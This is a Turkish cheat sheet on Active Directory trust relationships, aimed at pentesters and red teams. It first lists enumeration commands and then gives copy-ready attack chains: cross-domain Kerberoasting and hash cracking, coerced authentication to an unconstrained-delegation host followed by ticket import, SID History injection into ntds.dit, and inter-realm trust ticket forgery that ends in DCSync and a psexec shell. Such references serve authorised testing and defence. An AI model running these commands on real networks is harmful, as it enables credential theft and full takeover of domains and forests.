# Keşif (Enumeration)
```powershell
// Güven İlişkisi Yönü (Trust Direction)

// Güven İlişkisi Türü (Trust Type)

// Güven İlişkisi Öznitelikleri (Trust Attributes)
NON_TRANSITIVE       0x00000004 (4)      Forest Wide
UPLEVEL_ONLY         0x00000008 (8)      Only Kerberos
FILTER_SIDS          0x00000040 (64)     SID History Injection
TREAT_AS_EXTERNAL    0x00000400 (1024)   Hard SID Filtering
```

# Active Directory Güven İlişkisi (Trust) Keşfi — Kopya Kağıdı

Yetkili sızma testleri, red team çalışmaları ve AD güvenlik değerlendirmelerinde Active Directory (AD) güven ilişkilerini keşfetmek, haritalamak ve anlamak için kapsamlı bir başvuru kaynağı.

### 1. PowerShell Active Directory Modülü (`RSAT-AD-PowerShell`)
```powershell
# Modülü içe aktar
Import-Module ActiveDirectory

# Mevcut domain için tüm güven ilişkilerini listele
Get-ADTrust -Filter *

# Güven ilişkilerini tüm özellikleriyle listele
Get-ADTrust -Filter * -Properties *

# Belirli bir domain
Get-ADTrust -Identity "target.local"

# Forest düzeyinde güven bilgisi
Get-ADForest | Select-Object -ExpandProperty Domains
(Get-ADForest).UpperBound
Get-ADForest -Identity target.local | fl *

# Domain bilgisi
Get-ADDomain
Get-ADDomain -Identity child.target.local

# Güven yönü karşılıkları:
# 0 = Devre Dışı, 1 = Gelen (Inbound), 2 = Giden (Outbound), 3 = Çift Yönlü (Bidirectional)
```

## 2. PowerView (PowerSploit / Dev-Branch)

PowerView, güven ilişkisi haritalaması için en kapsamlı çevrimdışı AD keşif araçlarından biri olmaya devam etmektedir.

```powershell
# İçe aktar
Import-Module .\PowerView.ps1
# veya
. .\PowerView.ps1

# Domain güven ilişkisi keşfi (mevcut domain)
Get-DomainTrust

# Belirli bir domain için güven ilişkileri
Get-DomainTrust -Domain target.local

# Ortamdaki TÜM güven ilişkilerini özyinelemeli olarak haritala (temel komut)
Get-DomainTrustMapping

# Forest güven ilişkileri
Get-ForestTrust
Get-ForestTrust -Forest target.local

# Forest domain'leri
Get-ForestDomain
Get-ForestDomain -Forest target.local

# Yabancı kullanıcılar / gruplar (domain'ler arası üyeliğe sahip nesneler — aktif güven istismar yollarını gösterir)
Get-DomainForeignUser
Get-DomainForeignGroupMember

# Mevcut domain'de olup diğer domain'lerdeki gruplara üye olan kullanıcıları bul
Get-DomainGroupMember -Domain target.local -Identity "Domain Admins"

# Domain'ler arası uygulanabilecek GPO'ları bul
Get-DomainGPO -Domain target.local
```

### 3. `ldapsearch`
```bash
# trustedDomain nesnelerini keşfetmek için anonim / kimlik doğrulamalı bağlantı
ldapsearch -x -H ldap://<DC_IP> -D "user@target.local" -w 'Password1' \
  -b "CN=System,DC=target,DC=local" "(objectClass=trustedDomain)" \
  trustPartner trustDirection trustType trustAttributes securityIdentifier

# Global Catalog (port 3268) kullanarak tüm forest genelinde arama
ldapsearch -x -H ldap://<DC_IP>:3268 -D "user@target.local" -w 'Password1' \
  -b "DC=target,DC=local" "(objectClass=trustedDomain)"
```

# Domain'ler Arası (Cross-Domain) Kerberoasting
```powershell
# OXSIUM.LOCAL içindeyiz ve Çift Yönlü (Bidirectional) güven ilişkisine sahibiz
.\Rubeus.exe kerberoast /domain:warzone.oxsium.local /dc:192.168.0.199 /outfile:C:\Tools\hashes.txt

hashcat -m 13100 kerb_hashes.txt wordlist.txt
```

# Forest'lar Arası (Cross-Forest) Kısıtlamasız Delegasyon
```powershell
Get-ADTrust -Identity warzone.oxsium.local -Properties TrustAttributes | Select TrustAttributes

# Yetkili kullanıcılar gerekir
# UNCON-PC artık warzone.oxsium.local üzerinde kısıtlamasız delegasyon ile yapılandırılmıştır
.\Rubeus.exe monitor /interval:5 

# Üst domain'in DC'sini kendi kısıtlamasız delegasyonlu makinesine kimlik doğrulamaya zorla
.\SpoolSample.exe WIN-MAIN-SERVER.oxsium.local UNCON-PC.warzone.oxsium.local
OR
dir \\UNCON-PC.warzone.oxsium.local\c$

.\Rubeus.exe ptt /ticket:BASE64_TICKET_HERE
```

# SID History Saldırısı
```powershell
https://www.thehacker.recipes/ad/persistence/sid-history

netdom trust warzone.oxsium.local /domain:oxsium.local /quarantine

// Bu güven ilişkisi için SID filtreleme etkin değil. Sunulan tüm SID'ler kabul edilir
                     |
          SID History Saldırı Potansiyeli

Get-DomainGroup "Enterprise Admins" -Domain oxsium.local | select name,objectsid

// DSInternals
Import-Module DSInternals

Stop-Service NTDS -Force
Add-ADDBSidHistory `
       -SamAccountName "warzoneadmin" `
       -SidHistory "S-1-5-21-767238238-2156610861-601915929-519" `
       -DBPath "C:\Windows\NTDS\ntds.dit" `
       -Force
Start-Service NTDS

Get-ADUser attacker -Properties SIDHistory | Select SamAccountName, SIDHistory

runas /user:warzoneadmin powershell.exe

whoami /groups
Unknown SID type S-1-5-21-767238238-2156610861-601915929-519  Group used for deny only
```

## Güven Bileti Sahteciliği (Trust Ticket Forgery)
```bash
# 1. Trust hesabının hash değerini bul
secretsdump.py corp.local/Administrator:Pass123@10.10.10.10 -just-dc-user 'PARTNER$'

# 2. CORP.LOCAL domain'inin SID değerini öğren
getPac.py -targetUser administrator corp.local/Administrator:Pass123

# 3. PARTNER.LOCAL domain'inin Domain SID değerini öğren
lookupsid.py corp.local/Administrator:Pass123@10.10.10.10 | grep "Domain SID"

# 4. Sahte Inter-Realm TGT oluştur (ticketer.py ile)
ticketer.py \
  -nthash [TRUST_KEY_HASH] \
  -domain corp.local \
  -domain-sid S-1-5-21-CORP-SID \
  -extra-sid S-1-5-21-PARTNER-SID-519 \   # 519 = Enterprise Admins!
  -spn krbtgt/partner.local \
  Administrator

# 5. Sahte bileti kullan
export KRB5CCNAME=Administrator.ccache

# 6. PARTNER.LOCAL DC sunucusuna DCSync uygula
secretsdump.py -k -no-pass partner.local/Administrator@dc02.partner.local -just-dc

# 7. Veya PSExec ile kabuk (shell) al
psexec.py -k -no-pass partner.local/Administrator@dc02.partner.local
```
